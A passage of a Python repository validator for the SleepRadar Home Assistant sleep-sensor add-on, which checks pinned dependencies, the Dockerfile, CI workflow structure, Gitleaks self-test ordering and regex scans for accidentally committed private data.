#!/usr/bin/env python3
"""Validate the public SleepRadar package."""

from __future__ import annotations

import argparse
import collections
import copy
import hashlib
import importlib.util
import io
import json
import re
import subprocess
import sys
import types
import urllib.error
import urllib.request
import xml.etree.ElementTree as ET
from pathlib import Path, PurePosixPath

if sys.version_info < (3, 11):
    raise SystemExit(
        "scripts/validate_repository.py requires Python 3.11 or newer "
        f"(running {sys.version.split()[0]}); it parses .conductor/settings.toml "
        "with the stdlib tomllib module. CI pins 3.12 and the add-on image is "
        "3.13, so a local venv older than 3.11 was never CI-equivalent anyway. "
        "Recreate it: rm -rf .venv && python3.12 -m venv .venv && "
        ".venv/bin/python -m pip install -r requirements-ci.txt"
    )

import tomllib  # noqa: E402  (guarded above: stdlib only from 3.11)

import yaml

ROOT = Path(__file__).resolve().parents[1]

# Shared configuration in these directories remains versioned and scanned.
# Reject these exact local-only files even if force-added despite .gitignore.
LOCAL_ONLY_FILES = frozenset({
    ".conductor/settings.local.toml",
    ".impeccable/hook.cache.json",
})

LEGACY_UNGATED_PHASES = {
    0: "Out of bed",
    1: "Awake",
    2: "Awake",
    3: "REM",
    4: "Light sleep",
    5: "Deep sleep",
}
IN_BED_CODES = frozenset({1, 2, 3, 4, 5})
ASLEEP_CODES = frozenset({3, 4, 5})
INDICATIVE_PHASES = {
    3: "REM (indicative)",
    4: "Light sleep (indicative)",
    5: "Deep sleep (indicative)",
}
INDICATIVE_DASHBOARD_PHASES = {
    3: "REM (indicative)",
    4: "Light (indicative)",
    5: "Deep (indicative)",
}
OCCUPANCY_ENTITY = "binary_sensor.bed_occupied"
EXPECTED_SLEEP_TEMPLATE_STATES = {
    "FP2 Sleep Phase": (
        "{% set occupancy = states('binary_sensor.bed_occupied') %} "
        "{% set code = states('sensor.aqara_fp2_sleep_sleep_state') | int(-1) %} "
        "{% set phases = { "
        "3: 'REM (indicative)', "
        "4: 'Light sleep (indicative)', "
        "5: 'Deep sleep (indicative)' "
        "} %} "
        "{% if occupancy == 'off' %}Out of bed "
        "{% elif occupancy == 'on' %}"
        "{{ phases.get(code, 'In bed — stage unknown') }} "
        "{% else %}Unknown{% endif %}"
    ),
    "FP2 Sleep Now": (
        "{% set occupancy = states('binary_sensor.bed_occupied') %} "
        "{% set code = states('sensor.aqara_fp2_sleep_sleep_state') | int(-1) %} "
        "{% set hr = states('sensor.aqara_fp2_sleep_heart_rate') %} "
        "{% set br = states('sensor.aqara_fp2_sleep_respiration_rate') %} "
        "{% set names = { "
        "3: 'REM (indicative)', "
        "4: 'Light sleep (indicative)', "
        "5: 'Deep sleep (indicative)' "
        "} %} "
        "{% if occupancy == 'off' %}Out of bed "
        "{% elif occupancy == 'on' and code in [3, 4, 5] %} "
        "{{ names[code] }} - heart {{ hr }}, breathing {{ br }} "
        "{% elif occupancy == 'on' %}In bed — stage unknown "
        "{% else %}Unknown{% endif %}"
    ),
    "FP2 Asleep": (
        "{% set occupancy = states('binary_sensor.bed_occupied') %} "
        "{% set code = states('sensor.aqara_fp2_sleep_sleep_state') | int(-1) %} "
        "{{ occupancy == 'on' and code in [3, 4, 5] }}"
    ),
}
EXPECTED_SLEEP_TEMPLATE_AVAILABILITY = (
    "{% set occupancy = states('binary_sensor.bed_occupied') %} "
    "{% set raw = states('sensor.aqara_fp2_sleep_sleep_state') %} "
    "{{ occupancy in ['on', 'off'] "
    "and (occupancy == 'off' "
    "or raw not in ['unavailable', 'unknown', 'none', none]) }}"
)
GHOST_VITALS_FIXTURE = "tests/fixtures/ghost-vitals-incident.json"
EXPECTED_OBJECT_IDS = {
    "aqara_fp2_sleep_heart_rate",
    "aqara_fp2_sleep_respiration_rate",
    "aqara_fp2_sleep_sleep_state",
    "aqara_fp2_sleep_body_movement",
    "aqara_fp2_sleep_illuminance",
}
# Entity-id suffixes that carry actual sleep data, independent of whatever
# mqtt_node_id an install uses. Anything touching one of these is subject to
# the occupancy gate; see check_automation_gates().
SLEEP_DATA_SUFFIXES = (
    "_sleep_state",
    "_heart_rate",
    "_respiration_rate",
    "_body_movement",
    "_illuminance",
)
EXPECTED_RUNTIME_REQUIREMENTS = [
    "paho-mqtt==2.2.0",
    "pycryptodome==4.5.0",
]
EXPECTED_CI_REQUIREMENTS = [
    "-r aqara_fp2_sleep/requirements.txt",
    "PyYAML==6.0.3",
    "yamllint==1.38.0",
]
CHECKOUT_ACTION = "actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1"
SETUP_PYTHON_ACTION = "actions/setup-python@5fda3b95a4ea91299a34e894583c3862153e4b97"
PYTHON_VERSION = "3.12"
PIP_AUDIT_VERSION = "2.10.1"
GITLEAKS_VERSION = "8.30.0"
GITLEAKS_LINUX_X64_SHA256 = (
    "79a3ab579b53f71efd634f3aaf7e04a0fa0cf206b7ed434638d1547a2470a66e"
)
CONDUCTOR_CLI_TEST_COMMAND = ".venv/bin/python tests/test_validate_repository_cli.py"
CONDUCTOR_BASELINE_COMMAND = (
    ".venv/bin/python videos/validate-gif-batch.py "
    "--check-baseline videos/gif-batch-baseline-sha256.json"
)
# Single source of truth for the pre-PR gate chain, in the documented order.
# Each entry is (local command, ci.yml step name, what the gate proves). The
# ci.yml step name is None where CI deliberately runs a different form: the
# whitespace gate compares a commit range in CI but the working tree locally.
# Both `.conductor/settings.toml` and the ci.yml `validate` job are checked
# against this one tuple, so a gate cannot be added to one and forgotten in
# the other.
CONDUCTOR_GATES = (
    ("git diff --check", None, None),
    (
        (
            ".venv/bin/python -m py_compile "
            "aqara_fp2_sleep/aqara_fp2_sleep_poller.py "
            "scripts/validate_repository.py "
            "videos/quiet_proof_loops.py "
            "videos/validate-gif-batch.py "
            "videos/build-gif-deliverables.py"
        ),
        "Check Python syntax",
        "compile-check the Python and GIF workflow entrypoints",
    ),
    (
        ".venv/bin/yamllint -c .yamllint .",
        "Lint YAML",
        "lint YAML with the repo config",
    ),
    (
        ".venv/bin/python scripts/validate_repository.py",
        "Validate add-on package",
        "run the repository validator",
    ),
    (
        ".venv/bin/python scripts/validate_repository.py --self-test",
        "Validator drift self-test",
        "run the repository validator self-test",
    ),
    (
        CONDUCTOR_CLI_TEST_COMMAND,
        "Test validator CLI",
        "test validator command-line behavior",
    ),
    (
        ".venv/bin/python tests/test_ha_app_docs_lint.py",
        "Test docs lint action",
        "test docs lint argument handling and workspace boundaries",
    ),
    (
        ".venv/bin/python tests/test_runtime_dependencies.py",
        "Test runtime dependencies",
        "test installed runtime pins, Aqara RSA encryption, and the MQTT client",
    ),
    (
        ".venv/bin/python videos/validate-gif-batch.py",
        "Validate GIF sources",
        "validate the tracked GIF sources without rendering",
    ),
    (
        ".venv/bin/python videos/validate-gif-batch.py --self-test",
        "GIF validator drift self-test",
        "run the GIF source validator self-test",
    ),
    (
        ".venv/bin/python videos/build-gif-deliverables.py --self-test",
        "GIF builder guard self-test",
        "run the non-rendering GIF builder guard self-test",
    ),
    (
        CONDUCTOR_BASELINE_COMMAND,
        "Check tracked published baseline",
        "check the tracked published binaries against the SHA-256 baseline",
    ),
    (
        "node tests/sleepradar-card.test.js",
        "Test SleepRadar card",
        "run the SleepRadar card test",
    ),
    (
        "bash -n aqara_fp2_sleep/run.sh",
        "Check run script syntax",
        "check the add-on run script syntax",
    ),
)
CONDUCTOR_REQUIRED_COMMANDS = tuple(command for command, _, _ in CONDUCTOR_GATES)
# ci.yml validate-job steps that legitimately run something other than a gate.
# Their run: bodies are content-checked individually below; they are not
# exempt from validation, only from the CONDUCTOR_GATES derivation.
CI_VALIDATE_SUPPORT_STEPS = frozenset({"Install dependencies", "Check whitespace"})
# Every named `run:` step in jobs.security and jobs.docker-build. Each one is
# individually validated below (require_run_pattern/step_by_name); this set
# exists only so an entirely new, unvalidated named step can be rejected by
# require_known_run_steps() instead of silently running unreviewed. Keep
# these names in lockstep with the step_run()/step_by_name() calls below —
# adding, renaming, or removing a named step requires updating both.
CI_SECURITY_STEPS = frozenset(
    {
        "Audit runtime Python dependencies",
        "Install Gitleaks",
        "Self-test secret scanner",
        "Self-test repo config detects and excludes correctly",
        "Scan current tree for secrets",
    }
)
CI_DOCKER_BUILD_STEPS = frozenset({"Build add-on image"})
# The complete, exact set of jobs this file knows how to validate, mapped to
# the named `run:` steps each one may contain. Every downstream check (SHA-pin
# scan, duplicate-name scan, per-job step checks) iterates this mapping, so a
# job added here is automatically covered by all of them and an undocumented
# extra job in ci.yml is rejected — see validate_workflow().
CI_KNOWN_RUN_STEPS = {
    "validate": CI_VALIDATE_SUPPORT_STEPS.union(
        step_name for _, step_name, _ in CONDUCTOR_GATES if step_name
    ),
    "security": CI_SECURITY_STEPS,
    "docker-build": CI_DOCKER_BUILD_STEPS,
}
# Derived, never hand-written: a job cannot be declared known without also
# declaring which named run: steps it may contain.
CI_JOB_NAMES = tuple(CI_KNOWN_RUN_STEPS)
FAVICON_SOURCE = "assets/sleepradar-mark.svg"
FAVICON_PATH = "favicon.svg"
DASHBOARD_PREVIEW_FIXTURE = "assets/last-night.fixture.json"
DASHBOARD_PREVIEW_SVG = "assets/last-night.svg"
FAVICON_VIEW_BOX = "0 0 128 128"
SHA_PINNED_ACTION = re.compile(r"^[^@\s]+@[0-9a-f]{40}$")
WATCHDOG_URL_PATTERN = re.compile(r"^(?:https?|tcp)://")

# One fingerprint per AREAS row of the poller: sha256 of
# "area|server|appid|appkey". Any change to a row fails check_area_signing_pairs
# until its fingerprint is updated here, which is the prompt to check the row
# against its live host. How each row was checked:
#   CN, USA  against their live hosts, 2026-10-01 (issue #40)
#   KR       a user's real sign-in (issue #40)
#   EU       daily use
#   RU       not checked; carried over from the original table
AREA_ROW_FINGERPRINTS = {
    "CN": "c795caeb7a691585c87e95f31f6dc9713eaad368a01bf393ea3b119d3d071837",
    "EU": "5ebd27e5380cf50bdbaf8cdf15477af6c007b81d1340c3a775466ede5389cc76",
    "KR": "c1701017578b9458f865c2d89af4d71d6ce6e0f89ea3868635d645d11871f228",
    "RU": "6a46165144876120fa01097b3aee05be000115ac3231c3684f434625f9cfa6cc",
    "USA": "66bf0711f11dedafca11d2196cc2d48403d5cbfccaca6baaab16c7c8ce98c151",
}


class ValidationError(Exception):
    """Raised by fail(); --self-test asserts these failures."""


PRIVATE_PATTERNS = {
    "mounted HA config path": re.compile(
        r"/(?:Volumes|mnt|media)/(?:[^/\s]+/)*(?:config|homeassistant)(?:/|\b)"
    ),
    "local HA token path": re.compile(
        r"(?:~|/(?:Users|home)/[^/\s]+)/\.(?:ha|homeassistant)[_-]token\b"
    ),
    "context artifact path": re.compile(r"\.context/"),
    "likely Aqara subject id": re.compile(r"lumi\d?\.[0-9a-f]{10,}", re.IGNORECASE),
    "likely email address": re.compile(
        r"\b[A-Z0-9._%+-]+@[A-Z0-9.-]+\.[A-Z]{2,}\b", re.IGNORECASE
    ),
    # Generic room vocabulary and room-qualified sleep/occupancy naming.
    # Ordinary light and thermostat placeholders remain valid examples.
    # Specific installation identifiers belong in the external terms file.
    "room-specific entity or label": re.compile(
        r"schlafzimmer|bedroom_(?:[a-z0-9]+_)*"
        r"(?:bed|occupancy|presence|sleep)(?:_[a-z0-9]+)*\b", re.IGNORECASE
    ),
    "local German bed label": re.compile(r"\bbett\b", re.IGNORECASE),
    "likely HA token": re.compile(r"eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9"),
}

TEXT_SUFFIXES = {
    ".md",
    ".py",
    ".sh",
    ".yaml",
    ".yml",
    ".txt",
    ".json",
    ".toml",
    ".js",
    ".html",
    ".svg",
    ".gitignore",
    ".Dockerfile",
}

SKIP_DIRS = {
    ".git",
    "__pycache__",
    ".pytest_cache",
    ".ruff_cache",
    ".venv",
    ".context",
    # Generated/vendored video output; only authored source is scanned.
    "node_modules",
    ".hyperframes",
    "renders",
    "snapshots",
}


def fail(message: str) -> None:
    raise ValidationError(message)


def normalize_template(value: str) -> str:
    return re.sub(r"\s+", " ", value).strip()


def read_effective_requirement_lines(rel: str) -> list[str]:
    path = ROOT / rel
    if not path.exists():
        fail(f"{rel} is missing")
    lines = []
    for raw_line in path.read_text(encoding="utf-8").splitlines():
        line = raw_line.strip()
        if line and not line.startswith("#"):
            lines.append(line)
    return lines


def validate_requirements() -> None:
    runtime = read_effective_requirement_lines("aqara_fp2_sleep/requirements.txt")
    if runtime != EXPECTED_RUNTIME_REQUIREMENTS:
        fail(
            "aqara_fp2_sleep/requirements.txt must contain exactly: "
            + ", ".join(EXPECTED_RUNTIME_REQUIREMENTS)
        )

    ci = read_effective_requirement_lines("requirements-ci.txt")
    if ci != EXPECTED_CI_REQUIREMENTS:
        fail(
            "requirements-ci.txt must contain exactly: "
            + ", ".join(EXPECTED_CI_REQUIREMENTS)
        )


def dockerfile_instructions(path: Path) -> list[str]:
    instructions = []
    current = ""
    for raw_line in path.read_text(encoding="utf-8").splitlines():
        line = raw_line.rstrip()
        stripped = line.strip()
        if not stripped or stripped.startswith("#"):
            continue
        current = f"{current} {stripped}" if current else stripped
        if current.endswith("\\"):
            current = current[:-1].rstrip()
            continue
        instructions.append(re.sub(r"\s+", " ", current))
        current = ""
    if current:
        instructions.append(re.sub(r"\s+", " ", current))
    return instructions


def validate_dockerfile() -> None:
    path = ROOT / "aqara_fp2_sleep/Dockerfile"
    instructions = dockerfile_instructions(path)
    copy_index = None
    pip_install_index = None
    for index, instruction in enumerate(instructions):
        upper = instruction.upper()
        if upper.startswith("COPY ") and re.search(
            r"\brequirements\.txt\s+/requirements\.txt\b", instruction
        ):
            copy_index = index
        if upper.startswith("RUN ") and "pip3 install" in instruction:
            if "-r /requirements.txt" in instruction:
                pip_install_index = index
            if re.search(r"\b(paho-mqtt|pycryptodome)\b", instruction):
                fail(
                    "aqara_fp2_sleep/Dockerfile must install runtime packages "
                    "through requirements.txt, not inline package names"
                )

    if copy_index is None:
        fail("aqara_fp2_sleep/Dockerfile must copy requirements.txt")
    if pip_install_index is None:
        fail(
            "aqara_fp2_sleep/Dockerfile must install with "
            "pip3 install --no-cache-dir -r /requirements.txt"
        )
    if copy_index > pip_install_index:
        fail(
            "aqara_fp2_sleep/Dockerfile must copy requirements.txt before "
            "the pip install layer"
        )


def load_workflow() -> dict:
    path = ROOT / ".github/workflows/ci.yml"
    with path.open(encoding="utf-8") as handle:
        workflow = yaml.safe_load(handle)
    if not isinstance(workflow, dict):
        fail(".github/workflows/ci.yml must parse as a YAML mapping")
    return workflow


def validate_workflow_permissions(workflow: dict) -> None:
    """Require the read-only workflow-level token grant.

    Split out of the file-reading path so the self-test can mutate it: a guard
    that only runs when the real ci.yml is parsed has no expect_fail fixture,
    so it can silently decay without the drift check noticing.
    """

    if workflow.get("permissions") != {"contents": "read"}:
        fail(".github/workflows/ci.yml must set permissions: contents: read")


def workflow_jobs() -> dict:
    workflow = load_workflow()
    validate_workflow_permissions(workflow)

    jobs = workflow.get("jobs")
    if not isinstance(jobs, dict):
        fail(".github/workflows/ci.yml must define jobs")
    return jobs


def job_steps(jobs: dict, name: str) -> list[dict]:
    steps = jobs[name].get("steps")
    if not isinstance(steps, list):
        fail(f".github/workflows/ci.yml jobs.{name}.steps must be a list")
    for step in steps:
        if not isinstance(step, dict):
            fail(f".github/workflows/ci.yml jobs.{name}.steps must be mappings")
    return steps


def require_action(steps: list[dict], action: str, job_name: str) -> dict:
    for step in steps:
        if step.get("uses") == action:
            return step
    fail(f".github/workflows/ci.yml jobs.{job_name} must use {action}")


def step_by_name(steps: list[dict], name: str) -> dict:
    for step in steps:
        if step.get("name") == name:
            return step
    fail(f".github/workflows/ci.yml is missing step: {name}")


def step_run(steps: list[dict], name: str) -> str:
    step = step_by_name(steps, name)
    run = step.get("run")
    if not isinstance(run, str):
        fail(f".github/workflows/ci.yml step {name!r} must have a run script")
    return run


def require_run_pattern(
    steps: list[dict], name: str, pattern: str, description: str
) -> None:
    if not re.search(pattern, step_run(steps, name), re.MULTILINE):
        fail(f".github/workflows/ci.yml step {name!r} must {description}")


def require_known_run_steps(steps: list[dict], known_names, job_name: str) -> None:
    """Reject any named `run:` step not in `known_names` for this job.

    Without this, a brand-new step with a name that has never been seen
    before (so it can't collide with an existing gate's name) would run
    completely unvalidated: it isn't a duplicate of a known step, and it
    isn't checked by any name-specific require_run_pattern()/step_by_name()
    call, so nothing in this file would ever look at it.

    Membership is keyed on the presence of a `run:` key, NOT on its parsed
    type. PyYAML types plain scalars, so `run: on` becomes True and
    `run: 123` becomes an int, while GitHub Actions stringifies and executes
    both — an isinstance(str) gate here would skip every check for them.

    An unnamed `run:` step is rejected with its own diagnostic: no name-keyed
    check can inspect it, so it cannot be documented. Unnamed `uses:` steps
    remain legitimate and are untouched here.
    """

    for step in steps:
        name = step.get("name")
        if "run" not in step:
            continue
        if not isinstance(step.get("run"), str):
            fail(
                f".github/workflows/ci.yml jobs.{job_name} step {name!r} must "
                "quote its run: script; unquoted YAML scalars such as `on` or "
                "`123` parse as bool/int here while GitHub Actions still runs "
                "them, which would skip every run-step check in this validator"
            )
        # An anonymous `run:` step is rejected too — no name-keyed check can
        # ever inspect it — but it needs its own diagnostic. Falling through to
        # the membership error below told the author to add `None` to
        # CI_KNOWN_RUN_STEPS. (Anonymous `uses:` steps stay legitimate; the
        # duplicate-name scan excludes them for that reason.)
        if name is None:
            fail(
                f".github/workflows/ci.yml jobs.{job_name} has an unnamed step "
                "with a run: script; give it a `name:` and document it in "
                "CI_KNOWN_RUN_STEPS in scripts/validate_repository.py, because "
                "every command check in this validator is keyed on the name"
            )
        if name not in known_names:
            fail(
                f".github/workflows/ci.yml jobs.{job_name} step {name!r} is not "
                "a documented step for this job; add it to CI_KNOWN_RUN_STEPS "
                "in scripts/validate_repository.py (and to CONDUCTOR_GATES, "
                ".conductor/settings.toml, CONTRIBUTING.md, and "
                ".github/PULL_REQUEST_TEMPLATE.md if it should also be a "
                "shared local/CI gate)"
            )


def validate_run_step_names(steps: list[dict], job_name: str) -> None:
    """Reject malformed names before name-based workflow checks run."""

    for step in steps:
        if "run" not in step:
            continue
        name = step.get("name")
        if name is None:
            continue
        if not isinstance(name, str) or not name.strip():
            fail(
                f".github/workflows/ci.yml jobs.{job_name} step name must be "
                f"a non-empty string, got {name!r}"
            )


def validate_workflow(jobs=None) -> None:
    jobs = workflow_jobs() if jobs is None else jobs

    # Every check below only inspects jobs named in CI_KNOWN_RUN_STEPS.
    # Without this, a brand-new job (e.g. jobs.deploy) with its own unpinned
    # actions and unreviewed run: steps would never be looked at by anything
    # in this file — the same "unseen name skips every check" bug already
    # closed at the step level (duplicate names, then undocumented steps
    # within an existing job), recurring one level up at job granularity.
    # sorted(key=str): a job id that YAML types as a bool (`on`, `yes`, `off`
    # are all legal GitHub job ids) would otherwise make a mixed-type sort
    # raise TypeError instead of reporting this actionable failure.
    extra_jobs = sorted(set(jobs) - set(CI_JOB_NAMES), key=str)
    if extra_jobs:
        fail(
            f".github/workflows/ci.yml defines undocumented job(s) {extra_jobs}; "
            "add them to CI_KNOWN_RUN_STEPS in scripts/validate_repository.py "
            "(which is what every per-job check iterates) and give them the "
            "same validation as validate/security/docker-build, or remove them"
        )
    # Required-job presence is checked here rather than in workflow_jobs() so
    # an injected jobs dict fails closed with a ValidationError instead of a
    # raw KeyError out of job_steps() — expect_fail() only catches the former.
    for name in CI_JOB_NAMES:
        if name not in jobs:
            fail(f".github/workflows/ci.yml must define jobs.{name}")
        if not isinstance(jobs[name], dict):
            fail(f".github/workflows/ci.yml jobs.{name} must be a mapping")

    # Derived from CI_KNOWN_RUN_STEPS, never a hand-written job list: a job
    # documented there is automatically covered by the duplicate-name scan,
    # the SHA-pin scan and the unknown-step scan below. A hardcoded list here
    # meant a job added per the error message above escaped all three.
    steps_by_job = {name: job_steps(jobs, name) for name in CI_JOB_NAMES}
    validate_steps = steps_by_job["validate"]
    security_steps = steps_by_job["security"]
    docker_steps = steps_by_job["docker-build"]
    all_steps = [step for steps in steps_by_job.values() for step in steps]

    # Validate run-step names before the duplicate-name Counter and the
    # known-step membership checks below. A YAML list or mapping in `name:` is
    # otherwise unhashable and crashes the validator instead of failing closed.
    for job_name, steps in steps_by_job.items():
        validate_run_step_names(steps, job_name)

    # step_by_name()/step_run() only ever inspect the FIRST step matching a
    # given name. Without this check, a second step reusing an existing gate's
    # name (e.g. a duplicate "Validate add-on package") would never be
    # inspected by require_run_pattern() — the exact "undocumented CI gate"
    # this file's drift checks exist to catch would slip through silently.
    for job_name, steps in steps_by_job.items():
        # Steps without a `name` (typically bare `uses:` steps) are legitimately
        # anonymous and excluded — only a repeated *actual* name is a bypass risk.
        duplicates = sorted(
            (
                name
                for name, count in collections.Counter(
                    step.get("name") for step in steps if step.get("name") is not None
                ).items()
                if count > 1
            ),
            key=str,
        )
        if duplicates:
            fail(
                f".github/workflows/ci.yml jobs.{job_name} has duplicate step "
                f"names: {duplicates}; every named-step lookup in this "
                "validator only inspects the first match, so a duplicate name "
                "can smuggle an unvalidated step past every check keyed on it"
            )

    uses = [step.get("uses") for step in all_steps if "uses" in step]
    for action in uses:
        if not isinstance(action, str) or not SHA_PINNED_ACTION.match(action):
            fail(f".github/workflows/ci.yml action is not SHA-pinned: {action}")

    validate_checkout = require_action(validate_steps, CHECKOUT_ACTION, "validate")
    if validate_checkout.get("with", {}).get("fetch-depth") not in (0, "0"):
        fail(
            ".github/workflows/ci.yml jobs.validate checkout must use "
            "fetch-depth: 0 so diff checks compare against the base commit"
        )
    require_action(security_steps, CHECKOUT_ACTION, "security")
    require_action(docker_steps, CHECKOUT_ACTION, "docker-build")

    for job_name, steps in [
        ("validate", validate_steps),
        ("security", security_steps),
    ]:
        setup_step = require_action(steps, SETUP_PYTHON_ACTION, job_name)
        if setup_step.get("with", {}).get("python-version") != PYTHON_VERSION:
            fail(
                f".github/workflows/ci.yml jobs.{job_name} setup-python must use "
                f"Python {PYTHON_VERSION}"
            )

    install_run = step_run(validate_steps, "Install dependencies")
    if not re.search(
        r"\bpython3?\s+-m\s+pip\s+install\s+-r\s+requirements-ci\.txt\b", install_run
    ):
        fail(".github/workflows/ci.yml must install requirements-ci.txt")

    # Structural, not substring: every required marker used to be accepted
    # anywhere in the body, so a step whose whole script was a `#` comment
    # passed while checking nothing. Require the two real command lines.
    whitespace_step = step_by_name(validate_steps, "Check whitespace")
    whitespace_env = whitespace_step.get("env")
    if not isinstance(whitespace_env, dict) or not {"BASE_SHA", "HEAD_SHA"} <= set(
        whitespace_env
    ):
        fail(
            ".github/workflows/ci.yml Check whitespace step must define "
            "BASE_SHA and HEAD_SHA in env"
        )
    expected_whitespace_env = {
        "BASE_SHA": "${{ github.event.pull_request.base.sha || github.event.before }}",
        "HEAD_SHA": "${{ github.sha }}",
    }
    for variable, expected in expected_whitespace_env.items():
        if whitespace_env.get(variable) != expected:
            fail(
                ".github/workflows/ci.yml Check whitespace step must derive "
                f"{variable} from the GitHub event ({expected!r})"
            )
    whitespace_lines = shell_command_lines(step_run(validate_steps, "Check whitespace"))
    for required in ['git diff --check "$BASE_SHA...$HEAD_SHA"', "git diff --check"]:
        if required not in whitespace_lines:
            fail(
                ".github/workflows/ci.yml Check whitespace step must compare "
                "the checked-out branch with git diff --check, as an executed "
                f"command line: {required}"
            )
    for command, step_name, purpose in CONDUCTOR_GATES:
        if step_name is None:
            continue
        require_run_pattern(validate_steps, step_name, ci_run_pattern(command), purpose)

    # Every named run: step in every known job must be a documented step, so a
    # brand-new (non-duplicate) name cannot run unreviewed. For jobs.validate
    # that means a declared CONDUCTOR_GATES gate or one of the two
    # content-checked support steps in CI_VALIDATE_SUPPORT_STEPS; anything else
    # would leave .conductor/settings.toml and CONTRIBUTING.md lagging CI.
    # Note this covers `run:` steps only — an extra SHA-pinned `uses:` step is
    # still accepted (see docs/repository-validation.md limitations).
    for job_name, steps in steps_by_job.items():
        require_known_run_steps(steps, CI_KNOWN_RUN_STEPS[job_name], job_name)

    for step in all_steps:
        run = step.get("run")
        if (
            isinstance(run, str)
            and re.search(r"\bpython3?\s+videos/build-gif-deliverables\.py\b", run)
            and not re.fullmatch(
                r"\s*python3?\s+videos/build-gif-deliverables\.py\s+--self-test\s*",
                run,
            )
        ):
            fail(".github/workflows/ci.yml must not render GIF deliverables")
    require_run_pattern(
        docker_steps,
        "Build add-on image",
        r"\bdocker\s+build\s+--build-arg\s+BUILD_VERSION=ci\s+aqara_fp2_sleep\b",
        "build the add-on image with the add-on directory as context",
    )

    audit_run = step_run(security_steps, "Audit runtime Python dependencies")
    if not re.search(
        rf"\bpython3?\s+-m\s+pip\s+install\s+pip-audit=={re.escape(PIP_AUDIT_VERSION)}\b",
        audit_run,
    ):
        fail(f".github/workflows/ci.yml must install pip-audit=={PIP_AUDIT_VERSION}")
    if not re.search(
        r"\bpip-audit\s+-r\s+aqara_fp2_sleep/requirements\.txt\s+--progress-spinner\s+off\b",
        audit_run,
    ):
        fail(".github/workflows/ci.yml must audit runtime requirements only")

    gitleaks_step = step_by_name(security_steps, "Install Gitleaks")
    env = gitleaks_step.get("env")
    if not isinstance(env, dict):
        fail(".github/workflows/ci.yml Install Gitleaks step must define env")
    if env.get("GITLEAKS_VERSION") != GITLEAKS_VERSION:
        fail(f".github/workflows/ci.yml must install Gitleaks {GITLEAKS_VERSION}")
    if env.get("GITLEAKS_SHA256") != GITLEAKS_LINUX_X64_SHA256:
        fail(".github/workflows/ci.yml has the wrong Gitleaks Linux x64 SHA256")
    install_gitleaks_run = step_run(security_steps, "Install Gitleaks")
    if (
        "sha256sum -c -" not in install_gitleaks_run
        or "gitleaks version" not in install_gitleaks_run
    ):
        fail(".github/workflows/ci.yml must verify and print the Gitleaks binary")

    self_test_run = step_run(security_steps, "Self-test secret scanner")
    for required in [
        "mktemp -d",
        "api_key",
        'gitleaks dir --no-banner --redact "$scan_dir"',
        "exit 1",
    ]:
        if required not in self_test_run:
            fail(
                ".github/workflows/ci.yml secret scanner self-test must assert "
                f"detection with: {required}"
            )

    # This control exercises .gitleaks.toml on the whole repository. The
    # separate default scanner check runs in a temporary directory, so it
    # would still pass with an overly broad repository allowlist. Check both cases,
    # matched against executed command lines rather than by substring:
    # substring matching accepted a step with the whole exclusion control
    # deleted (the bare scan is a substring of the `if` line, and the .gstack
    # filename appears in the trap line), and accepted a step whose every
    # marker sat in a `#` comment.
    config_selftest_lines = shell_command_lines(
        step_run(security_steps, "Self-test repo config detects and excludes correctly")
    )
    positive_control = "if gitleaks dir --no-banner --redact .; then"
    exclusion_scan = "gitleaks dir --no-banner --redact ."
    gstack_selftest_state = ".gstack/gitleaks-generated-state-self-test.json"
    required_lines = {
        # A bare `trap ` would accept `trap '' EXIT`, which cleans up nothing
        # and leaves both planted secrets in the workspace.
        "a cleanup trap naming both planted paths": lambda line: (
            line.startswith("trap ")
            and ".gitleaks-selftest" in line
            and gstack_selftest_state in line
        ),
        "a planted secret in a normal path": lambda line: (
            line.startswith("printf ")
            and "api_key" in line
            and ".gitleaks-selftest" in line
        ),
        "the positive control (config must detect it)": (
            lambda line: line == positive_control
        ),
        "a failing exit when detection does not happen": lambda line: line == "exit 1",
        "the same secret planted under generated .gstack state": lambda line: (
            line.startswith("printf ")
            and "api_key" in line
            and gstack_selftest_state in line
        ),
        "the exclusion control as its own scan (config must NOT flag it)": (
            lambda line: line == exclusion_scan
        ),
    }
    first_index = {}
    for description, matches in required_lines.items():
        index = next(
            (i for i, line in enumerate(config_selftest_lines) if matches(line)), None
        )
        if index is None:
            fail(
                ".github/workflows/ci.yml Gitleaks config self-test must prove "
                "the repo config both detects a planted secret and excludes "
                f"generated .gstack state; it is missing {description}"
            )
        first_index[description] = index

    # Presence alone is order-independent, so hoisting the exclusion scan above
    # the .gstack plant would keep every marker present while that scan ran
    # against a clean tree and proved nothing. Each control must be planted
    # before the scan that is supposed to react to it.
    for earlier, later in [
        (
            "a planted secret in a normal path",
            "the positive control (config must detect it)",
        ),
        (
            "the same secret planted under generated .gstack state",
            "the exclusion control as its own scan (config must NOT flag it)",
        ),
    ]:
        if first_index[earlier] > first_index[later]:
            fail(
                ".github/workflows/ci.yml Gitleaks config self-test runs "
                f"{later!r} before {earlier!r}; a scan that precedes its own "
                "planted input proves nothing"
            )

    scan_run = step_run(security_steps, "Scan current tree for secrets")
    if shell_command_lines(scan_run) != [
        "python3 tests/test_gitleaks_config.py",
        "gitleaks dir --no-banner --redact --verbose .",
    ]:
        fail(".github/workflows/ci.yml must test the poller exceptions and scan the tree")


def shell_command_lines(run: str) -> list[str]:
    """Return the executable lines of a run: script, without comments.

    Guards that match anywhere in the body are satisfiable by text inside a
    `#` comment, so every structural check works from this list instead.
    """

    lines = []
    for raw in run.splitlines():
        line = raw.strip()
        if line and not line.startswith("#"):
            lines.append(line)
    return lines


def ci_run_pattern(conductor_command: str) -> str:
    """Derive the anchored ci.yml run-step regex from a documented local gate.

    Conductor runs the workspace venv (`.venv/bin/python`); CI runs the
    runner's interpreter (`python` or `python3`). Deriving one from the other
    keeps a single gate list instead of two hand-maintained copies. The pattern
    is fully anchored so a step cannot satisfy its guard by running a
    *different* invocation that merely contains the expected substring.

    Only horizontal whitespace is allowed between tokens. `\\s` would match a
    newline, so a block scalar splitting the gate across lines matched the
    "fully anchored" pattern while the shell ran each line as its own command
    — the same fold normalized_shell_commands() refuses on the Conductor side.
    A single trailing newline is allowed because YAML block scalars end with
    one.
    """

    for prefix, replacement in (
        (".venv/bin/python ", r"python3?[ \t]+"),
        (".venv/bin/yamllint ", r"yamllint[ \t]+"),
    ):
        if conductor_command.startswith(prefix):
            rest = conductor_command[len(prefix) :]
            break
    else:
        if conductor_command.startswith(".venv/"):
            fail(
                "scripts/validate_repository.py cannot derive a CI pattern for "
                f"the gate {conductor_command!r}: CI has no workspace venv, so "
